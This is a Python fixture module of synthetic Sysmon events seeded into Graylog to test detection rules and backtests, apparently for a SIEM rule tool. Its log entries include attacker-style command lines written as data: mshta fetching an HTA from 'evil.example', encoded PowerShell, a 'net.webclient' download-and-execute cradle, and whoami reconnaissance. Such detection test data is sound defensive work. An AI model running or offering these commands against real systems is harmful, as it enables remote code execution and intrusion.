"""The messages the Graylog end-to-end tier searches, and what they imply (stdlib only).

Pure data, no network and no environment: ``seed.py`` sends it to Graylog's GELF HTTP input and the
target (``targets/graylog_container.py``) loads it by path to know what a search, a backtest or
``validate query --live`` must find. The tier's exact counts come from here; ``seed.py`` documents
nothing the numbers depend on, and the target's ``graylog_seed_data`` step proves that Graylog holds
what this file says, so a change to the data cannot silently move an expectation.

Two sets of messages:

* ``MESSAGES``: ten *recent* messages, spread over the last half hour. ``query`` and ``validate
  query --live`` find them with the default windows. They are never counted by a backtest, which
  replays whole UTC days that are over. A message that would fall before today's midnight (the seed
  ran in the first minutes of a UTC day) is moved to ``00:00:30`` today, so that the previous days
  hold exactly ``DAY_PLAN``, whatever the time of the run.
* ``DAY_PLAN``: the same ten messages on each of the three previous UTC days (``DAYS``), at fixed
  seconds of the day, plus one noise message on the fourth previous day, so that a three-day
  window starts after the oldest message of the stream (the backtest reads the age of the oldest
  message as the data retention, and a window that starts before it is ``clipped``).

Every time of ``DAY_PLAN`` ends in ``:30`` seconds, so that no message sits on the boundary of a
five-minute window, whichever way a run's window is open or closed.

Streams: ``sysmon`` holds every message that has an ``EventID``; ``network`` the ones with
``EventID`` 3; ``quiet`` none (its rule matches ``EventID`` 999).
"""

from __future__ import annotations

from typing import Any

MSHTA = r"c:\windows\system32\mshta.exe"
POWERSHELL = r"c:\windows\system32\windowspowershell\v1.0\powershell.exe"
WINWORD = r"c:\program files\microsoft office\root\office16\winword.exe"
EXPLORER = r"c:\windows\explorer.exe"

#: (minutes ago, host, fields). The rules of tests/fixtures/graylog match the
#: mshta ones (filter, `EventID:1 AND image_lc:/.*\\mshta\.exe/`) and the
#: winword -> powershell -enc ones (aggregation, 3 per `source` in 15 minutes).
MESSAGES: list[tuple[float, str, dict[str, Any]]] = [
    (
        2,
        "WS-01",
        {
            "EventID": 1,
            "image_lc": MSHTA,
            "parent_image_lc": EXPLORER,
            "command_line_lc": "mshta.exe https://evil.example/a.hta",
            "User": "alice",
            "Domain": "CONTOSO",
        },
    ),
    (
        4,
        "WS-02",
        {
            "EventID": 1,
            "image_lc": MSHTA,
            "parent_image_lc": EXPLORER,
            "command_line_lc": "mshta.exe https://evil.example/b.hta",
            "User": "bob",
            "Domain": "CONTOSO",
        },
    ),
    (
        5,
        "WS-03",
        {
            "EventID": 1,
            "image_lc": POWERSHELL,
            "parent_image_lc": WINWORD,
            "command_line_lc": "powershell.exe -enc aQBlAHgA",
            "User": "carol",
            "Domain": "CONTOSO",
            "ParentImage": WINWORD,
        },
    ),
    (
        6,
        "WS-03",
        {
            "EventID": 1,
            "image_lc": POWERSHELL,
            "parent_image_lc": WINWORD,
            "command_line_lc": "powershell.exe -encodedcommand aQBlAHgA",
            "User": "carol",
            "Domain": "CONTOSO",
            "ParentImage": WINWORD,
        },
    ),
    (
        7,
        "WS-03",
        {
            "EventID": 1,
            "image_lc": POWERSHELL,
            "parent_image_lc": "c:\\program files\\microsoft office\\root\\office16\\excel.exe",
            "command_line_lc": "powershell.exe iex(new-object net.webclient)",
            "User": "carol",
            "Domain": "CONTOSO",
            "ParentImage": "excel.exe",
        },
    ),
    (
        9,
        "WS-04",
        {
            "EventID": 1,
            "image_lc": r"c:\windows\system32\cmd.exe",
            "parent_image_lc": EXPLORER,
            "command_line_lc": "cmd.exe /c whoami",
            "User": "dave",
            "Domain": "CONTOSO",
        },
    ),
    (
        12,
        "WS-04",
        {
            "EventID": 1,
            "image_lc": r"c:\windows\system32\notepad.exe",
            "parent_image_lc": EXPLORER,
            "command_line_lc": "notepad.exe",
            "User": "dave",
            "Domain": "CONTOSO",
        },
    ),
    (
        15,
        "WS-05",
        {
            "EventID": 3,
            "image_lc": POWERSHELL,
            "DestinationIp": "203.0.113.9",
            "User": "erin",
            "Domain": "CONTOSO",
        },
    ),
    (
        20,
        "WS-05",
        {
            "EventID": 1,
            "image_lc": MSHTA,
            "parent_image_lc": EXPLORER,
            "command_line_lc": "mshta.exe vbscript:close()",
            "User": "erin",
            "Domain": "CONTOSO",
        },
    ),
    (
        25,
        "WS-06",
        {
            "EventID": 1,
            "image_lc": r"c:\windows\system32\whoami.exe",
            "parent_image_lc": EXPLORER,
            "command_line_lc": "whoami.exe",
            "User": "frank",
            "Domain": "CONTOSO",
        },
    ),
]


#: The previous whole UTC days that hold ``DAY_PLAN``, and the one before, with a noise message.
DAYS = (1, 2, 3)
NOISE_DAY = 4

#: (seconds into the UTC day, host, fields): one day.
DAY_PLAN: list[tuple[int, str, dict[str, Any]]] = [
    (3 * 3600 + 30, "WS-01", {**MESSAGES[0][2]}),
    (3 * 3600 + 150, "WS-02", {**MESSAGES[1][2]}),
    (10 * 3600 + 90, "WS-03", {**MESSAGES[2][2]}),
    (10 * 3600 + 150, "WS-03", {**MESSAGES[3][2]}),
    (10 * 3600 + 210, "WS-03", {**MESSAGES[4][2]}),
    (12 * 3600 + 30, "WS-05", {**MESSAGES[7][2]}),
    (12 * 3600 + 90, "WS-05", {**MESSAGES[7][2], "DestinationIp": "203.0.113.10"}),
    (
        12 * 3600 + 150,
        "WS-06",
        {**MESSAGES[7][2], "DestinationIp": "203.0.113.11", "User": "frank"},
    ),
    (15 * 3600 + 30, "WS-04", {**MESSAGES[5][2]}),
    (15 * 3600 + 330, "WS-04", {**MESSAGES[6][2]}),
]

#: The noise message of ``NOISE_DAY``, at 00:10:30: a network event, so that both streams hold data
#: older than a three day backtest window (a younger stream is clipped, hence incomplete).
NOISE = (630, "WS-06", {**MESSAGES[7][2]})

#: What the plan implies, per previous day. The target's ``graylog_seed_data`` step reads each of
#: these counts back from Graylog; the backtest and query steps assert against them.
PER_DAY = {
    "sysmon": 10,  # EventID:*
    "network": 3,  # stream `network`: EventID:3
    "event_id_1": 7,  # EventID:1
    "mshta": 2,  # EventID:1 AND image_lc:/.*\\mshta\.exe/ (03:00:30 and 03:02:30)
    "powershell_ws03": 3,  # PowerShell runs on WS-03 at 10:01:30, 10:02:30 and 10:03:30
    "ws_03": 3,  # source:WS-03
}


def recent(now: float, midnight: float) -> list[tuple[float, str, dict[str, Any]]]:
    """``MESSAGES`` as (unix timestamp, host, fields) for a seed run at *now*; *midnight* is today's
    00:00 UTC. A message that would be before 00:00:30 today is moved to it."""
    return [
        (max(now - minutes * 60, midnight + 30), host, fields) for minutes, host, fields in MESSAGES
    ]


def days(midnight: float) -> list[tuple[float, str, dict[str, Any]]]:
    """The previous days' messages as (unix time, host, fields); *midnight* is today's 00:00 UTC."""
    out: list[tuple[float, str, dict[str, Any]]] = []
    for day in DAYS:
        start = midnight - day * 86400
        out.extend((start + second, host, fields) for second, host, fields in DAY_PLAN)
    second, host, fields = NOISE
    out.append((midnight - NOISE_DAY * 86400 + second, host, fields))
    return out
